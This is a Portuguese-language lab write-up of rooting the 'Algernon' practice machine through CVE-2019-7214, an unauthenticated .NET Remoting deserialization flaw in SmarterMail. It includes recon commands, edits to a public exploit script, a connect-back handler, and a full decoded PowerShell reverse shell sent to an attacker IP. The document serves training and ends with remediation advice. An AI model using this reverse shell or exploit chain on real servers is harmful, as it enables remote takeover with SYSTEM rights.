---
tags: [pentest, ctf, writeup, offsec, smartermail]
alvo: "192.168.139.65"
hostname: "algernon"
plataforma: "OffSec Proving Grounds"
servico: "SmarterMail"
cve: "CVE-2019-7214"
nivel: "Easy"
status: "rooted"
data: "2026-09-24"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Algernon (192.168.139.65)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `49216_smartermail_cve2019-7214.py` (exploit modificado com IPs reais), `handler_ps_shell.py` (handler Python para capturar shell PowerShell).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → porta 9998 (SmarterMail) + porta 17001 (.NET Remoting)
  → Enum web (versão build 6919, Dez 2018) → deserialização .NET não autenticada
    → Exploração (CVE-2019-7214, exploit 49216.py) → shell como nt authority\system
      → Privesc: não necessária — SYSTEM obtido direto pelo exploit
```

**Resumo executivo:** A máquina expõe o servidor de e-mail SmarterMail build 6919, uma versão de 2018 vulnerável ao CVE-2019-7214. O serviço .NET Remoting na porta 17001 aceita objetos serializados sem autenticação; um payload malicioso dispara desserialização e executa PowerShell como `nt authority\system` — acesso máximo sem precisar de escalação de privilégios.

---

## Como pensar neste alvo

- **Observação inicial:** Várias portas Windows (135, 139, 445, 5040) e duas portas de aplicação incomuns: 9998 e 17001. A porta 17001 identificada pelo nmap como "MS .NET Remoting services" é o indicador-chave.
- **Restrição:** Não há restrição de autenticação no endpoint remoting — qualquer host pode enviar objetos serializados.
- **Pergunta ofensiva:** "SmarterMail build 6919 tem CVE público para o endpoint .NET Remoting?"
- **Hipótese:** Versão antiga de software de e-mail corporativo rodando em Windows → alta probabilidade de CVE sem patch.
- **Teste → resultado:** `searchsploit smartermail` retornou imediatamente `SmarterMail Build 6985 - Remote Code Execution (CVE-2019-7214)`. Build 6919 < 6985 → vulnerável confirmado.

---

## Conceitos para iniciante total

### .NET Remoting

- **O que é:** Tecnologia legada da Microsoft que permite que objetos .NET em um processo sejam acessados por outro processo — inclusive via rede, como se fossem locais.
- **Por que o bug existe:** O endpoint aceita objetos .NET serializados (convertidos para bytes para transmissão) sem verificar a origem ou autenticar quem envia. A desserialização de dados não confiáveis é intrinsecamente perigosa: o processo de reconstruir o objeto executa código arbitrário ao instanciar classes.
- **Efeito prático:** Qualquer um que alcance a porta 17001 pode enviar um payload serializado que force o servidor a executar um comando — neste caso, um reverse shell PowerShell.
- **Analogia:** É como um serviço de entrega que aceita qualquer pacote e o abre automaticamente sem verificar o remetente. O "pacote" pode conter instruções que fazem a empresa executar ações não autorizadas.

### Desserialização Insegura (.NET)

- **O que é:** Processo de converter bytes recebidos de volta em objeto .NET. Se os bytes representam uma classe perigosa (como `System.Diagnostics.Process`), o runtime .NET a instancia e executa o código embutido.
- **Por que o bug existe:** O framework .NET não impede por padrão a desserialização de tipos arbitrários via `BinaryFormatter` — qualquer tipo registrado no runtime pode ser instanciado.
- **Efeito prático:** O payload do exploit embute um `SortedSet` com um `Comparison<string>` que delega para `System.Diagnostics.Process.Start(cmd, args)` — efetivamente executando `powershell.exe -encodedCommand <reverse_shell>`.

### Reverse Shell via PowerShell

- **O que é:** Um script PowerShell que abre uma conexão TCP de saída do alvo para o atacante e passa stdin/stdout por essa conexão — dando ao atacante um prompt de comando no alvo.
- **Por que funciona:** Firewalls corporativos frequentemente bloqueiam conexões de entrada mas permitem saída. O alvo *conecta ao atacante*, não o contrário.
- **Efeito prático:** Após o exploit, o atacante recebe um prompt `PS C:\Windows\system32>` interativo rodando como SYSTEM.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.139.65` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167` |
| Hostname | `algernon` (sem necessidade de /etc/hosts) |
| Ferramentas usadas | `nmap`, `whatweb`, `curl`, `searchsploit`, `python3` |
| Exploit | SearchSploit ID 49216 / CVE-2019-7214 |
| Porta do listener | `9001` |

> ⚠️ Variáveis (`<IP_ALVO>`, `<IP_TUN0>`) só aparecem AQUI. No corpo, os valores reais estão hardcoded.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Descobrir a superfície de ataque — quais portas respondem no host Windows.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.139.65
```

**Como o comando foi montado:**

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta (17001 seria perdido num scan parcial) |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host Windows frequentemente bloqueia ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-24 12:50 -0300
Nmap scan report for 192.168.139.65
Host is up (0.14s latency).
Not shown: 63409 closed tcp ports (reset), 2112 filtered tcp ports (no-response)
PORT      STATE SERVICE
21/tcp    open  ftp
80/tcp    open  http
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
5040/tcp  open  unknown
9998/tcp  open  distinct32
17001/tcp open  unknown
49664-49669/tcp open  unknown
```

**O que observar:** Perfil claro de Windows (135, 139, 445). Portas 9998 e 17001 são incomuns — 9998 sugere aplicação web alternativa, 17001 sugere serviço de comunicação inter-processo.

**Decisão tomada:** Etapa 2 nas portas de interesse: 21, 80, 135, 139, 445, 5040, 9998, 17001.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p21,80,135,139,445,5040,9998,17001 -sC -sV -oN /tmp/nmap_192.168.139.65.txt 192.168.139.65
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p21,80,...` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (FTP anon, SMB info, HTTP titles) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida:**

```
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| 04-29-20  10:31PM       <DIR>          ImapRetrieval
| 09-24-26  08:47AM       <DIR>          Logs
| 04-29-20  10:31PM       <DIR>          PopRetrieval
|_04-29-20  10:32PM       <DIR>          Spool
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
9998/tcp  open  http          Microsoft HTTPAPI httpd 2.0
|_Requested resource was /interface/root
17001/tcp open  remoting      MS .NET Remoting services   ← CHAVE
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

**O que observar:**
- Porta 17001 identificada como **MS .NET Remoting services** — endpoint de desserialização exposto.
- FTP anônimo aberto com diretórios de e-mail (`ImapRetrieval`, `Spool`) — forte indício de servidor de e-mail.
- Porta 9998 redireciona para `/interface/root` — interface web de gerenciamento.

**Decisão tomada:** Investigar porta 9998 para identificar o produto e versão, depois buscar CVE para porta 17001.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** Identificar o produto na porta 9998 e sua versão exata para mapear ao CVE correto.

**O que fazer:**

```bash
curl -sI http://192.168.139.65 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.139.65
```

**Saída obtida:**

```
Server: Microsoft-IIS/10.0
X-Powered-By: ASP.NET
[http://192.168.139.65] [200 OK] Microsoft-IIS[10.0], Title[IIS Windows], X-Powered-By[ASP.NET]
```

A porta 80 é a página padrão do IIS — sem aplicação. Investigar porta 9998:

```bash
curl -sI http://192.168.139.65:9998
```

**Saída obtida:**

```
HTTP/1.1 302 Found
Location: /interface/root
Server: Microsoft-IIS/10.0
X-AspNetMvc-Version: 5.2
```

Redireciona para `/interface/root` — aplicação ASP.NET MVC. Checar versão no HTML:

```bash
curl -s http://192.168.139.65:9998/interface/root | grep -iE "version|build|smartermail|release"
```

**Saída obtida:**

```html
<!-- SmarterMail Copyright (c) 2003-2026 SmarterTools Inc.  All Rights Reserved. -->
var cssVersion = "100.0.6919.30414.8d65fc3f1d47d00";
var stProductVersion = "100.0.6919";
var stProductBuild = "6919 (Dec 11, 2018)";
```

**Decisão tomada:** SmarterMail build **6919** (Dez 2018) identificado. Ir direto ao searchsploit — sem necessidade de feroxbuster.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Hipótese/Objetivo:** SmarterMail build 6919 tem CVE público para o endpoint .NET Remoting na porta 17001?

```bash
searchsploit smartermail
```

**Saída obtida:**

```
SmarterMail Build 6985 - Remote Code Execution  | windows/remote/49216.py
  CVE: CVE-2019-7214
```

Build 6919 < 6985 → **vulnerável confirmado**.

```bash
searchsploit -m 49216
```

### Confirmar que o vetor existe no alvo

Antes de disparar o exploit, confirmar que a porta 17001 aceita conexões TCP:

```bash
# Nmap já confirmou: 17001/tcp open remoting MS .NET Remoting services
# Verificação adicional via TCP direto
python3 -c "import socket; s=socket.socket(); s.connect(('192.168.139.65',17001)); print('OK'); s.close()"
```

**Saída obtida:** `OK` — porta responde.

### Execução do exploit

O exploit [`49216_smartermail_cve2019-7214.py`](Artefatos/49216_smartermail_cve2019-7214.py) funciona assim:

1. Gera um payload PowerShell de reverse shell, encodado em Base64 (UTF-16LE sem BOM), padded para 1360 bytes.
2. Embute o payload em um objeto .NET serializado (`SortedSet<string>` com `ComparisonComparer` delegando para `System.Diagnostics.Process.Start`).
3. Monta uma mensagem no protocolo .NET Remoting (header `.NET`, versão, URI `tcp://host:17001/Servers`, payload).
4. Envia via socket TCP — o servidor desserializa e executa o PowerShell.

**Configurar os IPs no exploit:**

```bash
sed -i "s/HOST='192.168.1.1'/HOST='192.168.139.65'/" 49216.py
sed -i "s/LHOST='192.168.1.2'/LHOST='192.168.45.167'/" 49216.py
sed -i "s/LPORT=4444/LPORT=9001/" 49216.py
```

**Handler Python** (necessário pois `nc` fecha sem stdin interativo — ver Troubleshooting):

O arquivo [`handler_ps_shell.py`](Artefatos/handler_ps_shell.py) abre um socket TCP na porta 9001, aceita a conexão do alvo, envia uma sequência de comandos e captura as respostas:

```python
# Trecho do handler — envia comandos sequencialmente após receber o prompt
cmds = [
    b'whoami\r\n',
    b'hostname\r\n',
    b'type C:\\Users\\Administrator\\Desktop\\proof.txt\r\n',
    b'dir C:\\Users\\Administrator\\Desktop\\\r\n',
    b'dir C:\\Users\\\r\n',
    b'ipconfig\r\n',
]
```

**Execução:**

```bash
python3 handler_ps_shell.py &
sleep 2
python3 49216.py
```

**Payload transportado ao alvo** — *executado no alvo, não no atacante*:

```powershell
powershell.exe -encodedCommand <base64 do reverse shell>
# Decodificado:
$client = New-Object System.Net.Sockets.TCPClient("192.168.45.167",9001);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes,0,$bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);
    $sendback = (iex $data 2>&1 | Out-String);
    $sendback2 = $sendback + "PS " + (pwd).Path + "> ";
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
    $stream.Write($sendbyte,0,$sendbyte.Length);
    $stream.Flush()
};
$client.Close()
```

**Saída obtida:**

```
Listening on 9001...
Connected from ('192.168.139.65', 49785)
nt authority\system
PS C:\Windows\system32> algernon
PS C:\Windows\system32> 24dc88bdc5c5b115d273c50ef0a36a00
```

**Shell obtido como `nt authority\system`** — acesso máximo sem necessidade de escalação.

---

## Fase 4 — Pós-exploração

Shell é PowerShell remoto. Reconhecimento imediato via handler:

```powershell
whoami
hostname
type C:\Users\Administrator\Desktop\proof.txt
dir C:\Users\Administrator\Desktop\
dir C:\Users\
ipconfig
```

**Saída obtida:**

```
nt authority\system

algernon

24dc88bdc5c5b115d273c50ef0a36a00

    Directory: C:\Users\Administrator\Desktop
Mode     LastWriteTime   Length Name
-a----   4/29/2020 9:29 PM  1450  Microsoft Edge.lnk
-a----   9/24/2026 8:47 AM    34  proof.txt

    Directory: C:\Users
d----- 4/29/2020  .NET v4.5
d----- 4/29/2020  .NET v4.5 Classic
d----- 5/2/2022   Administrator
d----- 4/23/2020  dean
d-r--- 4/22/2020  Public

Windows IP Configuration
Ethernet adapter Ethernet0:
   IPv4 Address: 192.168.139.65
   Subnet Mask:  255.255.255.0
   Default Gateway: 192.168.139.254
```

**Usuários locais:** `Administrator`, `dean` — máquina standalone (sem AD).

**Flag de root (proof.txt):**

```
24dc88bdc5c5b115d273c50ef0a36a00
```

> Privesc não necessária — exploit entregou SYSTEM diretamente.

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `nc -lnvp 9001` fecha imediatamente após receber conexão | `nc` sem stdin interativo encerra o processo quando o pipe fecha; o PowerShell detecta EOF e fecha o socket | Substituir `nc` por handler Python (`handler_ps_shell.py`) que envia comandos programaticamente e lê respostas com timeout |
| Primeira tentativa com porta 4455 não produziu output | Listener foi iniciado, conexão chegou, mas nc fechou antes de capturar saída | Mesma causa acima; mudança de porta não resolve o problema raiz |
| `socat TCP-LISTEN:9001 -` também fechou sem output | `socat` com `-` (stdio) tem comportamento similar ao nc sem stdin real | Handler Python resolveu definitivamente |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| CVE-2019-7214 — Desserialização .NET Remoting não autenticada | SmarterMail expõe endpoint .NET Remoting TCP sem autenticação; `BinaryFormatter` instancia tipos arbitrários incluindo `System.Diagnostics.Process` | Atualizar SmarterMail para build ≥ 6985; desativar .NET Remoting e substituir por WCF com autenticação; bloquear porta 17001 no firewall perimetral |
| Versão de software com anos de defasagem (2018 → 2026) | Ausência de patch management | Implementar processo de patching com SLA; monitorar CVEs do software instalado |

---

## Glossário

- **CVE-2019-7214** — Falha de desserialização no endpoint .NET Remoting do SmarterMail builds < 6985; permite RCE não autenticado.
- **.NET Remoting** — Tecnologia legada da Microsoft para comunicação entre processos via rede; desatualizada e insegura por design (substituída por WCF).
- **Desserialização insegura** — Processo de reconstruir objetos a partir de bytes recebidos da rede sem validar o tipo — permite instanciar classes arbitrárias e executar código.
- **BinaryFormatter** — Serializador .NET legado que não restringe tipos instanciáveis; oficialmente descontinuado pela Microsoft por razões de segurança.
- **RCE** — Remote Code Execution; execução de código arbitrário no servidor alvo.
- **Reverse shell** — O alvo conecta de volta ao atacante, dando ao atacante um prompt de comando no alvo.
- **nt authority\system** — Conta de mais alto privilégio no Windows; equivalente ao `root` no Linux; não pertence a nenhum usuário humano.
- **SmarterMail** — Servidor de e-mail corporativo para Windows desenvolvido pela SmarterTools.
- **PowerShell encoded command** — Flag `-encodedCommand` do PowerShell aceita um script em Base64 UTF-16LE; contorna restrições de caracteres especiais em argumentos de linha de comando.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Porta 17001 identificada como MS .NET Remoting pelo nmap `-sV`
- [x] Versão do SmarterMail obtida diretamente do JS da página (build 6919)
- [x] Exploit localizado via `searchsploit smartermail` — sem necessidade de GitHub
- [x] Vetor confirmado (porta 17001 aceita TCP antes de disparar exploit)
- [x] IPs reais hardcoded no exploit (não variáveis)
- [x] Privesc: não necessária — SYSTEM direto
- [x] proof.txt localizado via comando `type` no shell
- [x] Artefatos salvos em `Artefatos/`

---

## Cadeia de exploração resumida

```
nmap -p- → portas 21, 80, 9998, 17001 (e Windows padrão)
  → curl porta 9998 → SmarterMail build 6919 (Dez 2018)
    → nmap -sV porta 17001 → MS .NET Remoting services
      → searchsploit smartermail → CVE-2019-7214 (exploit 49216.py)
        → modificar IPs no exploit → handler Python na porta 9001
          → python3 exploit.py → desserialização .NET → PowerShell executa
            → reverse shell → nt authority\system
              → type C:\Users\Administrator\Desktop\proof.txt → 24dc88bdc5c5b115d273c50ef0a36a00
```
